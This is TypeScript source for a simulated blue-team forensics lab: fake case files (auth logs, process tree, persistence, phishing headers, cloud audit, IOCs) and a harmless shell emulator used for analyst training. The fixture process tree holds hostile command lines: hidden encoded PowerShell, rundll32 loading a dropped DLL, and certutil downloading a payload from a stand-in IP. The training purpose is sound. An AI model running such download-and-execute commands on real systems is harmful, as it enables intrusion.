  { path: '/home/analyst/README.txt', content: 'BlueTeamDeck lab VM (simulated).\nEvidence lives under /cases. Nothing here is a real host.\nTry: ls /cases, cat /cases/notes.txt, grep -i failure /cases/auth.log\n' },
  { path: '/cases/notes.txt', content: 'Shift notes (simulated case):\n- Finance user reported a slow laptop after opening an invoice.\n- VPN gateway saw repeated failures overnight.\n- Collect: auth.log, process tree, browser downloads, persistence.\n' },
  {
    path: '/cases/auth.log',
    content: [
      '2027-01-02T08:01:00Z host=VPN-GW-01 user=svc.backup src=203.0.113.77 action=failure EventCode=4625',
      '2027-01-02T08:02:00Z host=VPN-GW-01 user=svc.backup src=203.0.113.77 action=failure EventCode=4625',
      '2027-01-02T08:03:00Z host=VPN-GW-01 user=svc.backup src=203.0.113.77 action=failure EventCode=4625',
      '2027-01-02T08:04:00Z host=WS-FIN-014 user=a.rahman src=10.20.4.31 action=success EventCode=4624',
      '2027-01-02T08:19:00Z host=VPN-GW-01 user=svc.backup src=203.0.113.77 action=success EventCode=4624',
      '2027-01-02T08:25:00Z host=WS-HR-022 user=j.okafor src=10.20.5.44 action=success EventCode=4624',
    ].join('\n') + '\n',
  },
  {
    path: '/cases/process-tree.txt',
    content: [
      'explorer.exe (4100)',
      '  WINWORD.EXE invoice.docm (5120)',
      '    powershell.exe -nop -w hidden -enc ... (6124)',
      '      rundll32.exe %TEMP%\\upd.dll,Start (6201)',
      '        certutil.exe -urlcache -f http://198.51.100.77/payload.bin (6400)',
    ].join('\n') + '\n',
  },
  {
    path: '/cases/artifacts/persistence.txt',
    content: [
      'RunKey HKCU\\...\\Run\\Updater = rundll32.exe C:\\Users\\a.rahman\\AppData\\Local\\Temp\\upd.dll,Start',
      'ScheduledTask \\Microsoft\\Windows\\Defrag\\ScheduledDefrag (legitimate)',
      'Prefetch POWERSHELL.EXE last run 2027-01-02 09:03 run count 3',
      'ShimCache upd.dll executed flag set, modified 2027-01-02 09:04',
    ].join('\n') + '\n',
  },
  {
    path: '/cases/artifacts/browser.txt',
    content: [
      'Download invoice.docm from http://198.51.100.77/invoice.docm at 2027-01-02 09:01',
      'Visit https://docs.example.org/policy at 2027-01-02 08:40',
    ].join('\n') + '\n',
  },

  {
    path: '/cases/email-headers.txt',
    content: [
      'Return-Path: <bounce@payroll-verify.example>',
      'From: Payroll Team <payroll@payroll-verify.example>',
      'Reply-To: helpdesk@payroll-verify.example',
      'Subject: Urgent: verify payroll bank details',
      'Authentication-Results: spf=pass (lookalike domain) dkim=none dmarc=fail (alignment: From domain is not corp.example)',
      'X-Gateway: delivered (lookalike-domain rule not yet tuned)',
      'URL in body: https://payroll-verify.example/verify',
    ].join('\n') + '\n',
  },
  {
    path: '/cases/cloud-audit.txt',
    content: [
      '08:31 caller=cloud.admin@example.com ip=203.0.113.201 op=Microsoft.Authorization/roleAssignments/write target=ext-contractor role=Owner',
      '08:34 caller=cloud.admin@example.com ip=203.0.113.201 op=Microsoft.Storage/storageAccounts/listKeys/action rg=rg-data',
      '08:37 caller=cloud.admin@example.com ip=203.0.113.201 op=Microsoft.Network/networkSecurityGroups/securityRules/write rule=allow-rdp-3389 source=0.0.0.0/0',
      '08:39 caller=cloud.admin@example.com ip=203.0.113.201 op=Microsoft.Insights/diagnosticSettings/delete (logging removed)',
    ].join('\n') + '\n',
  },
  {
    path: '/cases/cti-feed.txt',
    content: [
      'feed=partner-aggregator provenance=unknown (no source report attached)',
      'tlp=missing confidence=95 (unexplained) expires=missing',
      'indicator=192.0.2.200 type=ip first_seen=2026-11-01',
      'note=victim hostname WS-FIN-014 included in free text (sanitise before sharing)',
      'internal-case indicators carry TLP:AMBER, confidence and expiry by type',
    ].join('\n') + '\n',
  },
  {
    path: '/cases/artifacts/usb-lnk.txt',
    content: [
      'USBSTOR Disk&Ven_SanDisk first connected 2026-12-18 user=j.okafor (predates intrusion)',
      'LNK C:\\Users\\a.rahman\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\invoice.lnk target=C:\\Users\\a.rahman\\Downloads\\invoice.docm',
      'RecentDocs invoice.docm opened 2027-01-02 09:02 user=a.rahman',
    ].join('\n') + '\n',
  },
  { path: '/cases/iocs.txt', content: '198.51.100.77\n203.0.113.77\ntunnel.example.net\nupd.dll\ninvoice.docm\n' },
  ...ENTERPRISE_VM_FILES,
]

function resolvePath(cwd: string, target: string): string {
  const raw = target.startsWith('/') ? target : `${cwd}/${target}`
  const parts: string[] = []
  for (const p of raw.split('/')) {
    if (!p || p === '.') continue
    if (p === '..') parts.pop()
    else parts.push(p)
  }
  return '/' + parts.join('/')
}

const dirsOf = () => {
  const dirs = new Set<string>(['/'])
  for (const f of VM_FILES) {
    const parts = f.path.split('/').filter(Boolean)
    for (let i = 1; i < parts.length; i++) dirs.add('/' + parts.slice(0, i).join('/'))
  }
  return dirs
}

/** Synchronous SHA-256 (FIPS 180-4) so sha256sum is honest. */
export function sha256Hex(input: string): string {
  const K = [0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2]
  const bytes = new TextEncoder().encode(input)
  const bitLen = bytes.length * 8
  const padded = new Uint8Array((((bytes.length + 9 + 63) >> 6) << 6))
  padded.set(bytes)
  padded[bytes.length] = 0x80
  const dv = new DataView(padded.buffer)
  dv.setUint32(padded.length - 4, bitLen >>> 0)
  dv.setUint32(padded.length - 8, Math.floor(bitLen / 2 ** 32))
  let h = [0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19]
  const w = new Uint32Array(64)
  const rotr = (x: number, n: number) => (x >>> n) | (x << (32 - n))
  for (let block = 0; block < padded.length; block += 64) {
    for (let i = 0; i < 16; i++) w[i] = dv.getUint32(block + i * 4)
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i - 15], 7) ^ rotr(w[i - 15], 18) ^ (w[i - 15] >>> 3)
      const s1 = rotr(w[i - 2], 17) ^ rotr(w[i - 2], 19) ^ (w[i - 2] >>> 10)
      w[i] = (w[i - 16] + s0 + w[i - 7] + s1) >>> 0
    }
    let [a, b, c, d, e, f, g, hh] = h
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25)
      const ch = (e & f) ^ (~e & g)
      const t1 = (hh + S1 + ch + K[i] + w[i]) >>> 0
      const S0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22)
      const maj = (a & b) ^ (a & c) ^ (b & c)
      const t2 = (S0 + maj) >>> 0
      hh = g; g = f; f = e; e = (d + t1) >>> 0; d = c; c = b; b = a; a = (t1 + t2) >>> 0
    }
    h = h.map((v, i) => (v + [a, b, c, d, e, f, g, hh][i]) >>> 0)
  }
  return h.map((v) => v.toString(16).padStart(8, '0')).join('')
}

export interface ShellResult { output: string; state: VmState; clear?: boolean }

function runSingleShell(cmd: string, state: VmState, stdin: string | null): { output: string; state: VmState; clear?: boolean } {
  const args = cmd.match(/(?:[^\s"]+|"[^"]*")+/g)?.map(stripQuotes) ?? []
  const [bin, ...rest] = args
  const dirs = dirsOf()
  const fileAt = (p: string) => VM_FILES.find((f) => f.path === resolvePath(state.cwd, p))
  const readText = (p: string | undefined) => (p ? fileAt(p)?.content : stdin ?? undefined)
  switch (bin) {
    case 'help':
      return { output: 'Commands: ls [path] · cd <path> · pwd · cat <file> · grep [-i|-v|-c] <pat> [file] · head/tail [-n N] [file] · wc [-l] [file] · sort [-r] [file] · uniq [-c] [file] · cut -d<D> -f<N> [file] · strings [file] · base64 [-d] <file|str> · find <path> · sha256sum <file> · whoami · hostname · history · echo · clear · pipes (|)', state }
    case 'pwd': return { output: state.cwd, state }
    case 'whoami': return { output: 'analyst', state }
    case 'hostname': return { output: 'blueteamdeck-lab-vm (simulated)', state }
    case 'echo': return { output: rest.join(' '), state }
    case 'clear': return { output: '', state, clear: true }
    case 'history': return { output: state.history.map((h, i) => `${i + 1}  ${h}`).join('\n'), state }
    case 'ls': {
      const target = resolvePath(state.cwd, rest[0] ?? '.')
      if (VM_FILES.some((f) => f.path === target)) return { output: target.split('/').pop() ?? target, state }
      if (!dirs.has(target)) return { output: `ls: cannot access '${rest[0]}': No such file or directory`, state }
      const prefix = target === '/' ? '/' : target + '/'
      const names = new Set<string>()
      for (const f of VM_FILES) if (f.path.startsWith(prefix)) names.add(f.path.slice(prefix.length).split('/')[0])
      return { output: [...names].sort().join('  '), state }
    }
    case 'cd': {
      const target = resolvePath(state.cwd, rest[0] ?? '/home/analyst')
      if (!dirs.has(target)) return { output: `cd: no such file or directory: ${rest[0]}`, state }
      return { output: '', state: { ...state, cwd: target } }
    }
    case 'cat': {
      const f = rest[0] ? fileAt(rest[0]) : undefined
      return { output: f ? f.content.replace(/\n$/, '') : `cat: ${rest[0] ?? ''}: No such file or directory`, state }
    }
    case 'grep': {
      const flagStr = rest.filter((a) => a.startsWith('-')).join('')
      const pos = rest.filter((a) => !a.startsWith('-'))
      const [pattern, file] = pos
      const text = readText(file)
      if (!pattern || text === undefined) return { output: 'usage: grep [-i|-v|-c] <pattern> [file]', state }
      const ci = flagStr.includes('i')
      const inv = flagStr.includes('v')
      const cnt = flagStr.includes('c')
      const needle = ci ? pattern.toLowerCase() : pattern
      const lines = text.replace(/\n$/, '').split('\n').filter((l) => {
        const hay = ci ? l.toLowerCase() : l
        const hit = hay.includes(needle)
        return inv ? !hit : hit
      })
      if (cnt) return { output: String(lines.length), state }
      return { output: lines.join('\n') || '(no matches)', state }
    }
    case 'head': case 'tail': {
      const nIdx = rest.indexOf('-n')
      const n = nIdx >= 0 ? Number(rest[nIdx + 1]) || 10 : 10
      const file = rest.filter((a, i) => !a.startsWith('-') && i !== nIdx + 1)[0]
      const text = readText(file)
      if (text === undefined) return { output: `${bin}: ${file ?? ''}: No such file or directory`, state }
      const lines = text.replace(/\n$/, '').split('\n')
      return { output: (bin === 'head' ? lines.slice(0, n) : lines.slice(-n)).join('\n'), state }
    }
    case 'wc': {
      const file = rest.filter((a) => !a.startsWith('-'))[0]
      const text = readText(file)
      if (text === undefined) return { output: `wc: ${file ?? ''}: No such file or directory`, state }
      const count = text.split('\n').filter(Boolean).length
      return { output: file ? `${count} ${file}` : String(count), state }
    }
    case 'sort': {
      const rev = rest.includes('-r')
      const file = rest.filter((a) => !a.startsWith('-'))[0]
      const text = readText(file)
      if (text === undefined) return { output: `sort: ${file ?? ''}: No such file or directory`, state }
      const lines = text.replace(/\n$/, '').split('\n').sort()
      return { output: (rev ? lines.reverse() : lines).join('\n'), state }
    }
    case 'uniq': {
      const cnt = rest.includes('-c')
      const file = rest.filter((a) => !a.startsWith('-'))[0]
      const text = readText(file)
      if (text === undefined) return { output: `uniq: ${file ?? ''}: No such file or directory`, state }
      const lines = text.replace(/\n$/, '').split('\n').filter(Boolean)
      const out: string[] = []
      let prev = ''
      let n = 0
      for (const l of lines) {
        if (l === prev) { n++; continue }
        if (n) out.push(cnt ? `${String(n).padStart(4)} ${prev}` : prev)
        prev = l; n = 1
      }
      if (n) out.push(cnt ? `${String(n).padStart(4)} ${prev}` : prev)
      return { output: out.join('\n'), state }
    }
    case 'cut': {
      let delim = '\t'
      let fieldNum = 1
      const files: string[] = []
      for (let i = 0; i < rest.length; i++) {
        const a = rest[i]
        if (a.startsWith('-d')) delim = a.slice(2) || rest[++i] || '\t'
        else if (a.startsWith('-f')) fieldNum = Math.max(1, Number(a.slice(2) || rest[++i]) || 1)
        else files.push(a)
      }
      const text = readText(files[0])
      if (text === undefined) return { output: 'usage: cut -d<delim> -f<N> [file]', state }
      return { output: text.replace(/\n$/, '').split('\n').map((l) => l.split(delim)[fieldNum - 1] ?? '').join('\n'), state }
    }
    case 'strings': {
      const file = rest.filter((a) => !a.startsWith('-'))[0]
      const text = readText(file)
      if (text === undefined) return { output: `strings: ${file ?? ''}: No such file or directory`, state }
      return { output: (text.match(/[ -~]{4,}/g) ?? []).join('\n'), state }
    }
    case 'base64': {
      const decode = rest.includes('-d')
      const arg = rest.filter((a) => !a.startsWith('-'))[0]
      const text = arg ? (fileAt(arg)?.content.trim() ?? arg) : (stdin?.trim() ?? '')
      if (!text) return { output: 'usage: base64 [-d] <file|value>', state }
      try {
        return { output: decode ? Buffer.from(text, 'base64').toString('utf8') : Buffer.from(text, 'utf8').toString('base64'), state }
      } catch {
        return { output: 'base64: invalid input', state }
      }
    }
    case 'find': {
      const target = resolvePath(state.cwd, rest[0] ?? '.')
      const prefix = target === '/' ? '/' : target + '/'
      const found = VM_FILES.filter((f) => f.path === target || f.path.startsWith(prefix)).map((f) => f.path)
      return { output: found.join('\n') || `find: '${rest[0]}': No such file or directory`, state }
    }
    case 'sha256sum': {
      const f = rest[0] ? fileAt(rest[0]) : undefined
      return { output: f ? `${sha256Hex(f.content)}  ${rest[0]}` : `sha256sum: ${rest[0] ?? ''}: No such file or directory`, state }
    }
    default:
      return { output: `${bin}: command not found in this simulated VM. Type "help".`, state }
  }
}

export function runShell(command: string, state: VmState): ShellResult {
  const cmd = command.trim()
  const next: VmState = { cwd: state.cwd, history: cmd ? [...state.history, cmd] : state.history }
  if (!cmd) return { output: '', state: next }
  const stages = cmd.split('|').map((s) => s.trim()).filter(Boolean)
  let curState = next
  let stdin: string | null = null
  let clear = false
  for (const stage of stages) {
    const res = runSingleShell(stage, curState, stdin)
    curState = res.state
    if (res.clear) clear = true
    stdin = res.output
  }
  return { output: stdin ?? '', state: curState, ...(clear ? { clear: true } : {}) }
}

/** Run a lab submission with the right engine. Terminal/DFIR labs
 *  submit a command transcript (one command per line); the result
 *  rows are the final command outputs, one row per command. */
export function runLabTool(tool: LabTool, input: string, datasetId: string): RunResult {
  const dataset = LAB_DATASETS[datasetId]
  if (!dataset) return fail(`Unknown dataset ${datasetId}.`)
  switch (tool) {
    case 'spl': return runSpl(input, dataset)
    case 'kql': return runKql(input, dataset)
    case 'pcap': return runTshark(input, dataset)
    case 'sigma': return runSigma(input, dataset)
    case 'yara': return runYara(input, dataset)
    case 'terminal': case 'dfir': {
      let state: VmState = { cwd: '/home/analyst', history: [] }
      const rows: LabRow[] = []
      for (const line of input.split('\n').map((l) => l.trim()).filter(Boolean)) {
        const r = runShell(line, state)
        state = r.state
        rows.push({ command: line, output: r.output.slice(0, 2000) })
      }
      if (!rows.length) return fail('No commands submitted. Run commands in the terminal first.')
      return { ok: true, columns: ['command', 'output'], rows, summary: `${rows.length} commands executed` }
    }
  }
}
